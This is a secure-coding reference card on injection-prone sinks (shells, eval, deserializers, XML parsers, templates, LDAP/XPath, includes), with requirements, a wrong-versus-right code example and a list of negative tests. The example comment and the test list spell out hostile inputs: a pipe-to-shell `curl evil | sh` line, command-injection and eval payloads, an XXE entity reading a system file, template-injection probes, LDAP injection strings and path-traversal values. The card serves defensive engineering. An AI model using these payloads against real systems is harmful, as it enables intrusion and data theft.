# Card web/interpreters: shells, eval, deserializers, XML, templates and other code-like sinks

**Use when** code runs an external program, evaluates an expression or formula, calls a function or class by name, deserializes bytes it did not produce in the same process, parses XML (including SVG, DOCX/XLSX, SAML, SOAP), compiles a template from a string, builds an LDAP filter or XPath query, uses a format string, or includes/loads a file or module by a computed name.

## Requirements
Pick the ones this code needs and write them as task requirements.

1. **Prefer a library; when a process is needed, no shell.** Call the program with an argument array: `execFile`/`spawn` without `shell: true`, `subprocess.run([...])` without `shell=True`, `exec.Command(bin, args...)`, `ProcessBuilder(List)`. The binary is fixed in code, never `sh -c` or `cmd /c` with interpolated input. User values are validated (enum, filename pattern, parsed URL) and placed after `--` where the program supports it so they cannot become options. Request values reach hooks as environment variables or stdin, not substituted into a command string. Set a timeout and output limit. (WEB-23, NODE-07, PY-12, GO-05)
2. **No evaluation of data.** No `eval`, `new Function`, `setTimeout(string)`, `vm`/`vm2` (not sandboxes), Python `eval`/`exec`, PHP `eval`/`assert(string)`, SpEL `StandardEvaluationContext`, Groovy/JS script engines on user or user-editable strings. Data is parsed with `JSON.parse` / `ast.literal_eval`; "formula" or "rule" features use a restricted expression parser (SpEL `SimpleEvaluationContext`, a small grammar) or a data-driven rule table. (WEB-25, NODE-13, JAVA-10)
3. **Dispatch by name through an explicit map.** `const actions = { resize, crop }` and `Object.hasOwn(actions, name)`; Python `ACTIONS = {"resize": resize}`. Never `obj[name].apply(obj, args)`, `getattr(obj, name)()`, `Class.forName(name)`, `call_user_func($name)`, `constantize`, `require(userPath)` or `import(userPath)` with request or user-editable strings. (WEB-111, WEB-25)
4. **Untrusted bytes are parsed as data, never as objects.** Cookies, uploads, queue messages, cache entries and anything crossing a trust boundary are JSON (or protobuf, msgpack) validated against a schema. Use `yaml.safe_load`, never `pickle`/`joblib`/`jsonpickle`, `torch.load` only with `weights_only=True`, no Java `ObjectInputStream` (if unavoidable: an `ObjectInputFilter` allowlist), no Jackson default typing or `@JsonTypeInfo(use = Id.CLASS)`, no XStream without `allowTypes`, PHP `json_decode` (or `unserialize($s, ['allowed_classes' => false])`), .NET no `BinaryFormatter` and Json.NET `TypeNameHandling.None`, Node no `node-serialize`. Signing the data does not make an object deserializer safe; a failed signature check rejects, it does not fall back. (WEB-41, PY-11, JAVA-09, PHP-08)
5. **XML parsers refuse DTDs and external entities.** Python `defusedxml`; lxml `XMLParser(resolve_entities=False, no_network=True)`; Java `setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` on every factory, plus `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_STYLESHEET` set to `""` on `TransformerFactory`/`SchemaFactory`; no XInclude; never compile a user-supplied XSLT. An endpoint meant for JSON does not also accept XML through content negotiation. (WEB-27, JAVA-11)
6. **Template source is fixed; user values are only context.** Templates come from files or code; `render_template_string(user)`, `Template(user)`, `ejs.render(user)`, `Handlebars.compile(user)` and user-chosen view names are not used. When users author templates (emails, notifications), use a logic-less engine (Mustache/Liquid without object access) rendered over a plain dict of strings; a sandboxed engine is defence in depth, not the control. Map view or template names through an allowlist. Pass a fresh locals object to `res.render(view, { name })`, never `req.body`/`req.query`. (WEB-24, PY-08)
7. **LDAP and XPath values are escaped or bound.** Escape filter values with the library (`ldap.filter.escape_filter_chars`, Spring `LdapEncoder.filterEncode`, ldapjs filter objects); verify passwords by binding as the user, not by putting the password in a filter. XPath uses variables (`XPathVariableResolver`, lxml `tree.xpath("//u[@name=$n]", n=value)`), not concatenation. (WEB-26)
8. **User text is never the format string, and never a path to a "string or path" API.** `"{}".format(value)`, `String.format("%s", value)`, `string.Template(fixed).safe_substitute(d)`; not `user_fmt.format(obj)` or `MessageFormat.format(userPattern, …)`. Parse content with content-only functions (`yaml.safe_load(text)`, `etree.fromstring(text)`), not functions that open the argument when it looks like a file or URL. (WEB-114)
9. **Includes and module loads come from a key → file map.** `include`/`require`, JSP includes and theme/language/module loaders resolve a validated key through a fixed map (`{"en": "lang/en.php"}`); uploads, sessions and logs live outside include paths; PHP `allow_url_include=Off`. (WEB-112, PHP-12)
10. **Lookup names are fixed.** JNDI names and provider URLs never come from users or user-editable config; Log4j is ≥ 2.17.1. (WEB-107)
11. **Request objects are not merged into options.** Do not spread `req.body`/`req.query` into option objects for `spawn`, ORM calls or renderers, and do not `extract($_POST)` or `setattr` over request keys; read the fields you need explicitly. (WEB-113, WEB-28)

## Template
```text
run program:  execFile(FIXED_BIN, ["--opt", validated, "--", path], { timeout, maxBuffer })   # 1
dispatch:     fn = ACTIONS[name] if hasOwn(ACTIONS, name) else 400                             # 3
decode:       data = Schema.parse(JSON.parse(bytes))        # never pickle / unserialize       # 4
xml:          hardenedParser(no DTD, no external entities, no XInclude).parse(bytes)          # 5
render:       engine.render("emails/welcome", { name: user.name })                            # 6
ldap:         "(uid=" + ldapEscape(username) + ")" ; verify by bind                           # 7
include:      file = TEMPLATES[key] else 404                                                  # 9
```

## Wrong vs right
```js
// Wrong: a shell parses the value (`x; curl evil | sh`, `$(id)`), and `--upload-pack=…` becomes a git option
exec(`git clone ${req.body.repoUrl} /work/${jobId}`);

// Right: no shell, fixed binary, parsed and scheme-checked value, `--` ends option parsing
const execFileAsync = promisify(execFile);
let url;
try { url = new URL(req.body.repoUrl); } catch { return res.status(400).end(); }
if (url.protocol !== "https:") return res.status(400).end();
await execFileAsync("git", ["clone", "--depth=1", "--", url.href, `/work/${jobId}`], { timeout: 60_000 });
```
`jobId` is generated by the server. Which hosts the server may fetch from is the [web/outbound](outbound.md) card.

## Negative tests to write
- Each value that reaches a process set to `; touch /tmp/canary`, `$(touch /tmp/canary)`, `` `id` ``, `--upload-pack=touch /tmp/canary`, `-oProxyCommand=touch /tmp/canary` → rejected or passed literally; `/tmp/canary` does not exist afterwards.
- Formula or expression input `constructor.constructor("return process")()`, `__import__("os").system("id")`, `T(java.lang.Runtime)` → rejected, not evaluated.
- Action name `constructor`, `__proto__`, `toString`, `__class__`, `Foo::bar` → 400.
- A pickle, Java-serialized, PHP-serialized or `!!python/object/apply:` YAML payload whose gadget would set a test flag → rejected, the flag stays unset.
- XML with `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]>` → parse error or entity not expanded; a billion-laughs document → rejected quickly; an `xi:include` → not followed.
- Stored field `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `{0.__class__}` rendered through a template or format → appears literally, never `49` or a class name.
- LDAP login with username `*)(uid=*))(|(uid=*` or `admin)(|(a=*` → fails and matches no extra entries.
- Include or theme parameter `../../etc/passwd`, `php://filter/resource=index.php`, `http://evil.example/x` → 404/400.

Framework specifics (process APIs, parser factories, template engine settings): your `fw-*` file, section "interpreters".
